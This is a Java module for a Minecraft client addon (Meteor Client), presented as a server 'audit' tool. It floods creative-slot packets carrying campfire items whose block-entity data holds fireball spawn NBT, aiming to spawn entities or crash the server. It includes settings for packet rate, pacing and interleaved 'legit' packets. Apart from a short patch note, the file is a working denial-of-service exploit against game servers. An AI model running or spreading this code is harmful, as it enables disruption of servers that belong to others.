package com.example.addon.modules.crash;

import com.example.addon.AddonTemplate;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.packets.PacketEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.core.component.DataComponents;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.DoubleTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.network.protocol.game.ServerboundSetCreativeModeSlotPacket;
import net.minecraft.world.item.ItemStack;
import net.minecraft.world.item.Items;
import net.minecraft.world.item.component.TypedEntityData;
import net.minecraft.world.level.block.entity.BlockEntityTypes;
import java.util.Random;

/**
 * AUDIT: Creative Crash (entity-spawn payload via block-entity data)
 *
 * Sends CreativeInventoryActionC2SPacket placing a campfire ItemStack whose
 * DataComponentTypes.BLOCK_ENTITY_DATA carries a hand-crafted NbtCompound
 * with id="minecraft:small_fireball" and a random Pos. Tests whether the
 * server validates that the block-entity type in creative placement data is
 * consistent with the item, and whether entity-spawn NBT embedded in a
 * creative slot packet can trigger server-side entity creation.
 *
 * Historical variants of this technique have allowed clients to spawn
 * arbitrary entities by embedding entity NBT in creative item data, bypassing
 * the normal spawn-validation and operator-permission checks.
 *
 * Patch signal: on processing creative slot NBT, validate the BLOCK_ENTITY_DATA
 * "id" field against the item's expected block-entity type; strip or reject
 * any entity-spawn tags (non-block-entity "id" values) in client-supplied
 * component data before passing to world placement logic. Requires creative.
 *
 * Run against your OWN local server only.
 */
public class CreativeCrash extends Module {
    private final SettingGroup sgGeneral = settings.getDefaultGroup();

    private final Setting<Integer> amount = sgGeneral.add(new IntSetting.Builder()
        .name("amount").description("Packets per tick.")
        .defaultValue(15).min(1).sliderMax(100).build()
    );

    private final TestCadence cadence = new TestCadence(sgGeneral);
    private final PreStress preStress = new PreStress(sgGeneral);
    private final GracefulResponse gr = new GracefulResponse(sgGeneral);

    private final Setting<Boolean> autoDisable = sgGeneral.add(new BoolSetting.Builder()
        .name("auto-disable").description("Disable when kicked from the server.")
        .defaultValue(true).build()
    );
    private final Setting<Boolean> showStats = sgGeneral.add(new BoolSetting.Builder()
        .name("show-stats").description("Print tick + packet count on deactivate.")
        .defaultValue(true).build()
    );

    private int ticksActive = 0, packetsSent = 0;

    private final Random random = new Random();

    public CreativeCrash() {
        super(AddonTemplate.CRASH_CATEGORY, "creative-crash",
            "Sends creative-set-slot packets with a block-entity-data payload spawning fireballs. Requires creative mode.");
    }

    @Override
    public void onActivate() {
        ticksActive = 0; packetsSent = 0;
        cadence.onActivate(); gr.onActivate(this); preStress.onActivate(this);
    }

    @EventHandler
    private void onTick(TickEvent.Pre event) {
        if (mc.player == null) return;
        ticksActive++;
        gr.tick();
        if (!mc.player.getAbilities().instabuild) {
            error("Requires creative mode, toggling.");
            toggle();
            return;
        }
        if (!cadence.shouldFire()) return;

        CompoundTag tag = new CompoundTag();
        ListTag pos = new ListTag();
        pos.add(DoubleTag.valueOf(random.nextInt(0xFFFFFF)));
        pos.add(DoubleTag.valueOf(255));
        pos.add(DoubleTag.valueOf(random.nextInt(0xFFFFFF)));
        tag.putString("id", "minecraft:small_fireball");
        tag.put("Pos", pos);

        ItemStack stack = new ItemStack(Items.CAMPFIRE);
        stack.set(DataComponents.BLOCK_ENTITY_DATA, TypedEntityData.of(BlockEntityTypes.CAMPFIRE, tag));

        for (int i = 0; i < amount.get(); i++) {
            mc.player.connection.send(new ServerboundSetCreativeModeSlotPacket(1, stack));
            packetsSent++;
        }
        gr.markFired();
        TestCadence.sendLegit(mc.player, cadence.legitRatio());
    }

    @Override
    public void onDeactivate() {
        if (showStats.get()) {
            info("Summary: %d ticks active, %d packets sent.", ticksActive, packetsSent);
            gr.report(l -> info("%s", l));
        }
        preStress.onDeactivate();
    }

    @EventHandler
    private void onReceivePacket(PacketEvent.Receive event) { gr.onReceive(event.packet); }

    @EventHandler
    private void onGameLeft(GameLeftEvent event) {
        gr.onKick();
        if (autoDisable.get() && isActive()) toggle();
    }
}
